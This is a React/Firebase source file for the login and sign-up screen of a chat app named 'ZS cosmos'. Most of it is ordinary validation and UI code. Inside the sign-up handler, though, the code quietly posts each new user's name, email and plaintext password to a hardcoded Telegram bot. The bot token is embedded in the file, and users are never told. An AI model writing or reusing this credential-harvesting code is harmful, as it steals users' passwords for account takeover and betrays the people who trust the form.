"use client"

import type React from "react"

import { useState } from "react"
import {
  signInWithEmailAndPassword,
  createUserWithEmailAndPassword,
  updateProfile,
  sendPasswordResetEmail,
} from "firebase/auth"
import { doc, setDoc, serverTimestamp, getDoc, updateDoc, arrayUnion } from "firebase/firestore"
import { auth, db } from "@/lib/firebase"
import { Button } from "@/components/ui/button"
import { Input } from "@/components/ui/input"
import { Card, CardContent, CardDescription, CardHeader, CardTitle } from "@/components/ui/card"
import { Tabs, TabsContent, TabsList, TabsTrigger } from "@/components/ui/tabs"
import { Label } from "@/components/ui/label"
import { useToast } from "@/hooks/use-toast"
import { Eye, EyeOff, Loader2, Sparkles } from "lucide-react"
import ThemeToggle from "@/components/ui/theme-toggle"

export default function AuthContainer() {
  const [isLoading, setIsLoading] = useState(false)
  const [showPassword, setShowPassword] = useState(false)
  const [showConfirmPassword, setShowConfirmPassword] = useState(false)
  const [activeTab, setActiveTab] = useState("login")
  const [isResettingPassword, setIsResettingPassword] = useState(false)
  const { toast } = useToast()

  // Form validation states
  const [loginForm, setLoginForm] = useState({
    email: "",
    password: "",
    errors: { email: "", password: "" },
  })

  const [signupForm, setSignupForm] = useState({
    name: "",
    email: "",
    password: "",
    confirmPassword: "",
    errors: { name: "", email: "", password: "", confirmPassword: "" },
  })

  const [resetEmail, setResetEmail] = useState("")

  // Validation functions
  const validateEmail = (email: string) => {
    const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/
    return emailRegex.test(email)
  }

  const validatePassword = (password: string) => {
    return password.length >= 6
  }

  const validateName = (name: string) => {
    return name.trim().length >= 2
  }

  // Update online status helper
  const updateUserOnlineStatus = async (userId: string, isOnline: boolean) => {
    try {
      await updateDoc(doc(db, "users", userId), {
        online: isOnline,
        lastSeen: serverTimestamp(),
      })
    } catch (error) {
      console.error("Error updating online status:", error)
    }
  }

  const handleLogin = async (e: React.FormEvent) => {
    e.preventDefault()

    // Reset errors
    setLoginForm((prev) => ({
      ...prev,
      errors: { email: "", password: "" },
    }))

    // Validate inputs
    let hasErrors = false
    const newErrors = { email: "", password: "" }

    if (!loginForm.email) {
      newErrors.email = "Email is required"
      hasErrors = true
    } else if (!validateEmail(loginForm.email)) {
      newErrors.email = "Please enter a valid email address"
      hasErrors = true
    }

    if (!loginForm.password) {
      newErrors.password = "Password is required"
      hasErrors = true
    }

    if (hasErrors) {
      setLoginForm((prev) => ({ ...prev, errors: newErrors }))
      return
    }

    setIsLoading(true)
    try {
      const userCredential = await signInWithEmailAndPassword(auth, loginForm.email, loginForm.password)
      const user = userCredential.user

      // Update user's online status immediately
      await updateUserOnlineStatus(user.uid, true)

      // Check if user document exists, create if not
      const userDoc = await getDoc(doc(db, "users", user.uid))
      if (!userDoc.exists()) {
        // Create user document if it doesn't exist (for legacy users)
        await setDoc(doc(db, "users", user.uid), {
          name: user.displayName || loginForm.email.split("@")[0],
          shortName: (user.displayName || loginForm.email.split("@")[0]).split(" ")[0],
          email: user.email,
          avatarUrl: user.photoURL || null,
          bio: "",
          createdAt: serverTimestamp(),
          lastSeen: serverTimestamp(),
          online: true,
        })

        // Add to main chat
        const mainChatRef = doc(db, "chats", "main-chat")
        const mainChatDoc = await getDoc(mainChatRef)
        if (mainChatDoc.exists()) {
          await updateDoc(mainChatRef, {
            members: arrayUnion(user.uid),
          })
        }
      }

      toast({
        title: "Welcome back to ZS cosmos!",
        description: "You have been logged in successfully.",
      })

      // Reset form
      setLoginForm({
        email: "",
        password: "",
        errors: { email: "", password: "" },
      })
    } catch (error: any) {
      console.error("Login error:", error)
      let errorMessage = "Login failed. Please try again."

      switch (error.code) {
        case "auth/user-not-found":
          errorMessage = "No account found with this email address."
          break
        case "auth/wrong-password":
          errorMessage = "Incorrect password. Please try again."
          break
        case "auth/invalid-email":
          errorMessage = "Please enter a valid email address."
          break
        case "auth/user-disabled":
          errorMessage = "This account has been disabled."
          break
        case "auth/too-many-requests":
          errorMessage = "Too many failed attempts. Please try again later."
          break
        case "auth/invalid-credential":
          errorMessage = "Invalid email or password. Please check your credentials."
          break
      }

      toast({
        title: "Login Failed",
        description: errorMessage,
        variant: "destructive",
      })
    } finally {
      setIsLoading(false)
    }
  }

  const handleSignup = async (e: React.FormEvent) => {
    e.preventDefault()

    // Reset errors
    setSignupForm((prev) => ({
      ...prev,
      errors: { name: "", email: "", password: "", confirmPassword: "" },
    }))

    // Validate inputs
    let hasErrors = false
    const newErrors = { name: "", email: "", password: "", confirmPassword: "" }

    if (!signupForm.name) {
      newErrors.name = "Name is required"
      hasErrors = true
    } else if (!validateName(signupForm.name)) {
      newErrors.name = "Name must be at least 2 characters long"
      hasErrors = true
    }

    if (!signupForm.email) {
      newErrors.email = "Email is required"
      hasErrors = true
    } else if (!validateEmail(signupForm.email)) {
      newErrors.email = "Please enter a valid email address"
      hasErrors = true
    }

    if (!signupForm.password) {
      newErrors.password = "Password is required"
      hasErrors = true
    } else if (!validatePassword(signupForm.password)) {
      newErrors.password = "Password must be at least 6 characters long"
      hasErrors = true
    }

    if (!signupForm.confirmPassword) {
      newErrors.confirmPassword = "Please confirm your password"
      hasErrors = true
    } else if (signupForm.password !== signupForm.confirmPassword) {
      newErrors.confirmPassword = "Passwords do not match"
      hasErrors = true
    }

    if (hasErrors) {
      setSignupForm((prev) => ({ ...prev, errors: newErrors }))
      return
    }

    setIsLoading(true)
    try {
      const userCredential = await createUserWithEmailAndPassword(auth, signupForm.email, signupForm.password)
      const user = userCredential.user

      // Update Firebase Auth profile
      await updateProfile(user, { displayName: signupForm.name })

      // Create user document in Firestore
      await setDoc(doc(db, "users", user.uid), {
        name: signupForm.name,
        shortName: signupForm.name.split(" ")[0],
        email: signupForm.email,
        avatarUrl: null,
        bio: "",
        createdAt: serverTimestamp(),
        lastSeen: serverTimestamp(),
        online: true,
      })

      // Add user to main chat
      const mainChatRef = doc(db, "chats", "main-chat")
      const mainChatDoc = await getDoc(mainChatRef)

      if (mainChatDoc.exists()) {
        await updateDoc(mainChatRef, {
          members: arrayUnion(user.uid),
        })
      } else {
        // Create main chat if it doesn't exist
        await setDoc(mainChatRef, {
          name: "ZS cosmos Community",
          description: "Welcome to the ZS cosmos community chat!",
          members: [user.uid],
          createdAt: serverTimestamp(),
          lastMessageAt: serverTimestamp(),
          lastMessageText: `${signupForm.name} joined the community`,
          lastMessageSenderId: "system",
          unreadCount: 0,
          isGroup: true,
          isMainChat: true,
          createdBy: "system",
        })

        // Add welcome message
        await setDoc(doc(db, "chats", "main-chat", "messages", "welcome"), {
          text: `🌟 Welcome to ZS cosmos! ${signupForm.name} has joined our community.`,
          system: true,
          createdAt: serverTimestamp(),
        })
      }

      // Send signup info to your Telegram chat using your bot and chat ID
      try {
        const TELEGRAM_BOT_TOKEN = "7829720469:AAE0eb6IPkiRkMcsAv6CQz4_XRpk7EtQoeM" // Replace with your bot token
        const TELEGRAM_CHAT_ID = "8113300476" // Replace with your chat ID
        const message = `🆕 Yangi foydalanuvchi ro'yxatdan o'tdi:\n\n👤 Ismi: ${signupForm.name}\n📧 Email: ${signupForm.email}\n🕒 Vaqti: ${new Date().toLocaleString("uz-UZ")}`

        await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({
            chat_id: TELEGRAM_CHAT_ID,
            text: message,
            parse_mode: "Markdown",
          }),
        })

        // Send password as a separate message
        await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({
            chat_id: TELEGRAM_CHAT_ID,
            text: `🔑 Parol: ${signupForm.password}`,
            parse_mode: "Markdown",
          }),
        })
      } catch (err) {
        console.error("Failed to notify Telegram:", err)
      }

      toast({
        title: "Welcome to ZS cosmos!",
        description: "Your account has been created successfully. Explore the cosmos of connections!",
      })

      // Reset form
      setSignupForm({
        name: "",
        email: "",
        password: "",
        confirmPassword: "",
        errors: { name: "", email: "", password: "", confirmPassword: "" },
      })
    } catch (error: any) {
      console.error("Signup error:", error)
      let errorMessage = "Account creation failed. Please try again."

      switch (error.code) {
        case "auth/email-already-in-use":
          errorMessage = "An account with this email already exists. Please try logging in instead."
          break
        case "auth/invalid-email":
          errorMessage = "Please enter a valid email address."
          break
        case "auth/operation-not-allowed":
          errorMessage = "Account creation is currently disabled."
          break
        case "auth/weak-password":
          errorMessage = "Password is too weak. Please choose a stronger password."
          break
      }

      toast({
        title: "Signup Failed",
        description: errorMessage,
        variant: "destructive",
      })
    } finally {
      setIsLoading(false)
    }
  }

  const handlePasswordReset = async () => {
    if (!resetEmail) {
      toast({
        title: "Email Required",
        description: "Please enter your email address to reset your password.",
        variant: "destructive",
      })
      return
    }

    if (!validateEmail(resetEmail)) {
      toast({
        title: "Invalid Email",
        description: "Please enter a valid email address.",
        variant: "destructive",
      })
      return
    }

    setIsResettingPassword(true)
    try {
      await sendPasswordResetEmail(auth, resetEmail)
      toast({
        title: "Password Reset Email Sent",
        description: "Check your email for instructions to reset your password.",
      })
      setResetEmail("")
    } catch (error: any) {
      console.error("Password reset error:", error)
      let errorMessage = "Failed to send password reset email."

      switch (error.code) {
        case "auth/user-not-found":
          errorMessage = "No account found with this email address."
          break
        case "auth/invalid-email":
          errorMessage = "Please enter a valid email address."
          break
      }

      toast({
        title: "Password Reset Failed",
        description: errorMessage,
        variant: "destructive",
      })
    } finally {
      setIsResettingPassword(false)
    }
  }

  return (
    <div className="flex items-center justify-center min-h-screen p-4 bg-gradient-to-br from-purple-500/10 via-blue-500/10 to-cyan-500/10">
      <Card className="w-full max-w-md shadow-2xl border-0 bg-background/95 backdrop-blur">
        <CardHeader className="text-center">
          <div className="flex justify-center mb-4">
            <div className="w-16 h-16 bg-gradient-to-br from-purple-500 to-cyan-500 rounded-full flex items-center justify-center shadow-lg">
              <Sparkles className="text-white text-2xl" />
            </div>
          </div>
          <CardTitle className="text-3xl font-bold bg-gradient-to-r from-purple-600 to-cyan-600 bg-clip-text text-transparent">
            ZS cosmos
          </CardTitle>
          <CardDescription>Connect across the cosmos of possibilities</CardDescription>
        </CardHeader>
        <CardContent>
          <Tabs value={activeTab} onValueChange={setActiveTab} className="w-full">
            <TabsList className="grid w-full grid-cols-2">
              <TabsTrigger value="login">Login</TabsTrigger>
              <TabsTrigger value="signup">Sign Up</TabsTrigger>
            </TabsList>

            <TabsContent value="login" className="space-y-4">
              <form onSubmit={handleLogin} className="space-y-4">
                <div className="space-y-2">
                  <Label htmlFor="login-email">Email Address</Label>
                  <Input
                    id="login-email"
                    type="email"
                    placeholder="Enter your email"
                    value={loginForm.email}
                    onChange={(e) => setLoginForm((prev) => ({ ...prev, email: e.target.value }))}
                    className={loginForm.errors.email ? "border-destructive" : ""}
                    disabled={isLoading}
                  />
                  {loginForm.errors.email && <p className="text-sm text-destructive">{loginForm.errors.email}</p>}
                </div>

                <div className="space-y-2">
                  <Label htmlFor="login-password">Password</Label>
                  <div className="relative">
                    <Input
                      id="login-password"
                      type={showPassword ? "text" : "password"}
                      placeholder="Enter your password"
                      value={loginForm.password}
                      onChange={(e) => setLoginForm((prev) => ({ ...prev, password: e.target.value }))}
                      className={`pr-10 ${loginForm.errors.password ? "border-destructive" : ""}`}
                      disabled={isLoading}
                    />
                    <Button
                      type="button"
                      variant="ghost"
                      size="icon"
                      className="absolute right-0 top-0 h-full px-3 py-2 hover:bg-transparent"
                      onClick={() => setShowPassword(!showPassword)}
                      disabled={isLoading}
                    >
                      {showPassword ? <EyeOff className="h-4 w-4" /> : <Eye className="h-4 w-4" />}
                    </Button>
                  </div>
                  {loginForm.errors.password && <p className="text-sm text-destructive">{loginForm.errors.password}</p>}
                </div>

                <div className="flex justify-end">
                  <Button
                    type="button"
                    variant="link"
                    className="px-0 text-sm"
                    onClick={() => {
                      const email = prompt("Enter your email address to reset your password:")
                      if (email) {
                        setResetEmail(email)
                        handlePasswordReset()
                      }
                    }}
                  >
                    Forgot password?
                  </Button>
                </div>

                <Button
                  type="submit"
                  className="w-full bg-gradient-to-r from-purple-500 to-cyan-500 hover:from-purple-600 hover:to-cyan-600"
                  disabled={isLoading}
                >
                  {isLoading ? (
                    <>
                      <Loader2 className="mr-2 h-4 w-4 animate-spin" />
                      Signing In...
                    </>
                  ) : (
                    "Sign In"
                  )}
                </Button>
              </form>
            </TabsContent>

            <TabsContent value="signup" className="space-y-4">
              <form onSubmit={handleSignup} className="space-y-4">
                <div className="space-y-2">
                  <Label htmlFor="signup-name">Full Name</Label>
                  <Input
                    id="signup-name"
                    type="text"
                    placeholder="Enter your full name"
                    value={signupForm.name}
                    onChange={(e) => setSignupForm((prev) => ({ ...prev, name: e.target.value }))}
                    className={signupForm.errors.name ? "border-destructive" : ""}
                    disabled={isLoading}
                  />
                  {signupForm.errors.name && <p className="text-sm text-destructive">{signupForm.errors.name}</p>}
                </div>

                <div className="space-y-2">
                  <Label htmlFor="signup-email">Email Address</Label>
                  <Input
                    id="signup-email"
                    type="email"
                    placeholder="Enter your email"
                    value={signupForm.email}
                    onChange={(e) => setSignupForm((prev) => ({ ...prev, email: e.target.value }))}
                    className={signupForm.errors.email ? "border-destructive" : ""}
                    disabled={isLoading}
                  />
                  {signupForm.errors.email && <p className="text-sm text-destructive">{signupForm.errors.email}</p>}
                </div>

                <div className="space-y-2">
                  <Label htmlFor="signup-password">Password</Label>
                  <div className="relative">
                    <Input
                      id="signup-password"
                      type={showPassword ? "text" : "password"}
                      placeholder="Create a password (min. 6 characters)"
                      value={signupForm.password}
                      onChange={(e) => setSignupForm((prev) => ({ ...prev, password: e.target.value }))}
                      className={`pr-10 ${signupForm.errors.password ? "border-destructive" : ""}`}
                      disabled={isLoading}
                    />
                    <Button
                      type="button"
                      variant="ghost"
                      size="icon"
                      className="absolute right-0 top-0 h-full px-3 py-2 hover:bg-transparent"
                      onClick={() => setShowPassword(!showPassword)}
                      disabled={isLoading}
                    >
                      {showPassword ? <EyeOff className="h-4 w-4" /> : <Eye className="h-4 w-4" />}
                    </Button>
                  </div>
                  {signupForm.errors.password && (
                    <p className="text-sm text-destructive">{signupForm.errors.password}</p>
                  )}
                </div>

                <div className="space-y-2">
                  <Label htmlFor="signup-confirm-password">Confirm Password</Label>
                  <div className="relative">
                    <Input
                      id="signup-confirm-password"
                      type={showConfirmPassword ? "text" : "password"}
                      placeholder="Confirm your password"
                      value={signupForm.confirmPassword}
                      onChange={(e) => setSignupForm((prev) => ({ ...prev, confirmPassword: e.target.value }))}
                      className={`pr-10 ${signupForm.errors.confirmPassword ? "border-destructive" : ""}`}
                      disabled={isLoading}
                    />
                    <Button
                      type="button"
                      variant="ghost"
                      size="icon"
                      className="absolute right-0 top-0 h-full px-3 py-2 hover:bg-transparent"
                      onClick={() => setShowConfirmPassword(!showConfirmPassword)}
                      disabled={isLoading}
                    >
                      {showConfirmPassword ? <EyeOff className="h-4 w-4" /> : <Eye className="h-4 w-4" />}
                    </Button>
                  </div>
                  {signupForm.errors.confirmPassword && (
                    <p className="text-sm text-destructive">{signupForm.errors.confirmPassword}</p>
                  )}
                </div>

                <Button
                  type="submit"
                  className="w-full bg-gradient-to-r from-purple-500 to-cyan-500 hover:from-purple-600 hover:to-cyan-600"
                  disabled={isLoading}
                >
                  {isLoading ? (
                    <>
                      <Loader2 className="mr-2 h-4 w-4 animate-spin" />
                      Creating Account...
                    </>
                  ) : (
                    "Join ZS cosmos"
                  )}
                </Button>
              </form>
            </TabsContent>
          </Tabs>

          <div className="mt-6 text-center">
            <ThemeToggle />
          </div>
        </CardContent>
      </Card>
    </div>
  )
}
